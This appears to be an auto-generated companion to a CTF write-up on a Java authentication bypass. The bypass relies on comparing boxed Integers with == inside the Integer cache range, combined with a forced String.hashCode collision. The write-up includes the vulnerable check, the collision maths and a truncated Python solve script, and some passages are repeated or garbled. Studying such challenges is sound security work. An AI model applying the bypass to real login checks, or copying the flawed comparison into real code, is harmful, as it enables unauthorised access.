# BushBash cachebrowns — JVM Integer Caching Auth Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5196556390588E07`
> Repository: r3b0rnsh4d0ws/ctf-archive
> Original path: writeups/BushBash/Pwn/bushbash_cachebrowns.md
> Source: https://github.com/r3b0rnsh4d0ws/ctf-archive/blob/554b7511a5aaaa12143fbda0dd6c65a093ca81ad/writeups/BushBash/Pwn/bushbash_cachebrowns.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** CTF Archive
**Difficulty:** 

## Description

== on two Integers is reference equality, not value equality. input.hashCode() returns a primitive int that is auto-boxed through Integer.valueOf(), which returns a cached shared instance for values in the range -128..127. The array literal's 110 element is also auto-boxed through valueOf(-110) → the *same* cached object. ⇒ Any 16+ char string whose hashCode() is -110 passes auth(). All other permitted values are outside the cache range and are simply unreachable via ==.

## Concept

== on two Integers is reference equality, not value equality. input.hashCode() returns a primitive int that is auto-boxed through Integer.valueOf(), which returns a cached shared instance for values in the range -128..127. The array literal's 110 element is also auto-boxed through valueOf(-110) → the *same* cached object. ⇒ Any 16+ char string whose hashCode() is -110 passes auth(). All other permitted values are outside the cache range and are simply unreachable via ==.

## Objective

Reproduce the documented solution for BushBash cachebrowns — JVM Integer Caching Auth Bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The bug
- Building the collision
- Building the collision (command 2)
- Solve

## Tools

netcat, python

## Phases

### analysis: The bug

== on two Integers is reference equality, not value equality. input.hashCode() returns a primitive int that is auto-boxed through Integer.valueOf(), which returns a cached shared instance for values in the range -128..127. The array literal's 110 element is also auto-boxed through valueOf(-110) → the *same* cached object. ⇒ Any 16+ char string whose hashCode() is -110 passes auth(). All other permitted values are outside the cache range and are simply unreachable via ==.

```java
static Integer[] PERMITTED_HASHCODES = new Integer[] {
        982114681, ..., -110, ..., 128
};

static boolean auth(Integer inputHash){
    for (Integer permittedHashcode : PERMITTED_HASHCODES) {
        if(permittedHashcode == inputHash){ return true; }   // reference compare!
    }
    return false;
}
```

**Expected:** returns a primitive int that is auto-boxed through Integer.

### analysis: Building the collision

Java String.hashCode(): Collision: "7CCCm;'(c*_w=v\u5aff\x1e" (16 chars, hash -110).

Documented artifact:
h = 0; for each char c: h = 31*h + c        (32-bit int arithmetic)

### analysis: Building the collision (command 2)

Java String.hashCode(): Collision: "7CCCm;'(c*_w=v\u5aff\x1e" (16 chars, hash -110).

Documented artifact:
full = H*31*31 + x*31 + y  ≡  -110  (mod 2^32)
d = (-110 - H*31*31) mod 2^32
if d < 31*65536:  x = d//31, y = d%31   (both valid char values)

### exploitation: Solve

Perform the documented Solve step.

```python
import socket, random
TARGET = (-110) & 0xFFFFFFFF
def jhash(s):
    h = 0
    for c in s: h = (h*31 + ord(c)) & 0xFFFFFFFF
    return h
random.seed(1337)
found = None
for _ in range(200000):
    p = ''.join(chr(random.randint(33,126)) for _ in range(14))
    d = (TARGET - jhash(p)*31*31) & 0xFFFFFFFF
    if d  <REDACTED_FLAG>
```

## Lessons Learned

- Integer == Integer (and Boolean, Character, Python small-int interning, Ruby symbols) — always treat boxed-primitive == as reference equality.
- Integer.valueOf cache range is -128..127; anything in an allowed-list inside that range becomes a free bypass primitive.
- Java String.hashCode() collisions for a *specific* target hash are trivial: d = (target - H*31²) mod 2^32, last two chars = d//31, d%31.
- "pwn" challenges aren't always memory-corruption — language-runtime quirks count.

## Source

- Repository: `r3b0rnsh4d0ws/ctf-archive`
- Path: `writeups/BushBash/Pwn/bushbash_cachebrowns.md`
- Commit: `554b7511a5aaaa12143fbda0dd6c65a093ca81ad`
- URL: https://github.com/r3b0rnsh4d0ws/ctf-archive/blob/554b7511a5aaaa12143fbda0dd6c65a093ca81ad/writeups/BushBash/Pwn/bushbash_cachebrowns.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
